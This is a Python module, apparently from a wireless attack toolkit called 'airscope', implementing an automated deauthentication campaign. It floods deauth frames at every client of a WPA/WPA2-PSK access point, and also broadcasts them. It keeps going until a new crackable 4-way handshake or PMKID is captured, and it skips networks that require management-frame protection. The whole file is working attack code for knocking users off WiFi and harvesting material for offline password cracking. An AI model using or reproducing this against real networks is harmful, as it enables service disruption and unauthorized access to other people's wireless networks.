"""Deauth campaign: provoke a WPA/WPA2-PSK re-handshake for the always-on capture.

Round-robins each associated client with a two-way deauth burst, then a broadcast
deauth at the end of each round, until the passive capture records a NEW crackable
handshake (or the user stops). It needs no fake MAC and no association: a
channel-only lease for TX, and the sink for the stop condition. The always-on
capture fills ``ap.handshakes``; deauth only kicks clients into re-handshaking.
"""
from __future__ import annotations

import logging

from airscope.crack.handshake import crackable_pairs, pmkid_crackable
from airscope.dot11.mac import str_to_mac

from . import treelog
from .campaign import Campaign

logger = logging.getLogger(__name__)

BURST_ROUNDS = 10        # deauth_client rounds per client per pass (matches the one-shot X)
BCAST_COUNT = 20         # broadcast-deauth frames at the end of each round
DEAUTH_BURST_SEC = 0.5   # per-round blocking-flood window (runs off the event loop)
SETTLE_SEC = 6.0         # wait after a burst for the provoked handshake to land

_PSK_AKMS = (0x02, 0x04, 0x06)   # PSK, FT-PSK, PSK-SHA256: yield a crackable 4-way


class DeauthCampaign(Campaign):
    """Deauth a WPA/WPA2-PSK target's clients until the capture records a new handshake."""

    button_id = "btn-deauth"
    key = "deauth"
    hotkey = ("D", "AutoDeauth")
    idle_label = "AutoDeauth"
    run_label = "Stop Deauth"
    idle_variant = "primary"
    run_variant = "error"

    @classmethod
    def visible(cls, ap) -> bool:
        """WPA/WPA2-PSK only: a PSK-family AKM must be confirmed and the AP must not
        require PMF (which protects the deauth). Hides WEP/open/SAE-only/unconfirmed."""
        if getattr(ap, "pmf_required", False):
            return False
        return bool(set(_PSK_AKMS) & set(getattr(ap, "akm_suites", None) or ()))

    def __init__(self, array, target, log=None):
        super().__init__(ap=target, array=array)
        self.target = target
        self.log = log or (lambda _m: None)
        self.client_acks = 0
        self.client_sent = 0
        self.bcast_sent = 0
        self.captured = False
        self._baseline = 0

    def _crackable_count(self) -> int:
        """How many crackable handshakes (4-way pairs + plain-PSK PMKIDs) the sink holds."""
        ap = self.array.access_points.get(self.target.bssid.lower())
        if ap is None:
            return 0
        total = 0
        for hs in ap.handshakes.values():
            total += len(crackable_pairs(hs))
            if hs.pmkid and pmkid_crackable(hs):
                total += 1
        return total

    def _new_capture(self) -> bool:
        """A crackable handshake landed since we started (baseline guards a pre-existing one)."""
        return self._crackable_count() > self._baseline

    def _target_clients(self) -> list[str]:
        target = self.target.bssid.lower()
        own = self.array.forged_macs
        return [mac for mac, c in self.array.clients.items()
                if (c.bssid or "").lower() == target and mac not in own]

    async def _settle(self) -> None:
        await self.array.wait_until(lambda: self._new_capture() or self.stopped, SETTLE_SEC)

    async def _loop(self) -> None:
        self._baseline = self._crackable_count()
        self.log(treelog.leaf(f"targeting {len(self._target_clients())} client(s) + broadcast"))
        # ack_tally arms the RX-side ACK counter so we keep the "client ACKs" readout the old
        # per-frame deauth_client gave -- without its cost: that path watched for each ACK inline
        # and the Textual render loop starved it to ~a couple bursts in 120 s, so almost no deauth
        # reached the air (the AutoDeauth button "captured nothing"). deauth_flood sprays off the
        # event loop (see WlanInterface.deauth_flood); _settle() then leaves the kicked client the
        # quiet window it needs to reassociate and emit a capturable 4-way.
        async with self.array.lease(channel=self.target.channel, iface=self.iface,
                                    ack_tally=True) as iface:
            while not self.stopped and not self._new_capture():
                clients = self._target_clients()
                self.log(f"Deauthing [cyan]{len(clients)} client(s) + broadcast[/cyan]…")
                self.client_sent += await iface.deauth_flood(
                    self.target.bssid, clients, duration_s=DEAUTH_BURST_SEC)
                acks = 0
                for mac in clients:
                    try:
                        acks += iface.acks_seen(str_to_mac(mac))
                    except Exception:
                        pass
                self.client_acks = acks
                await self._settle()
        self.captured = self._new_capture()
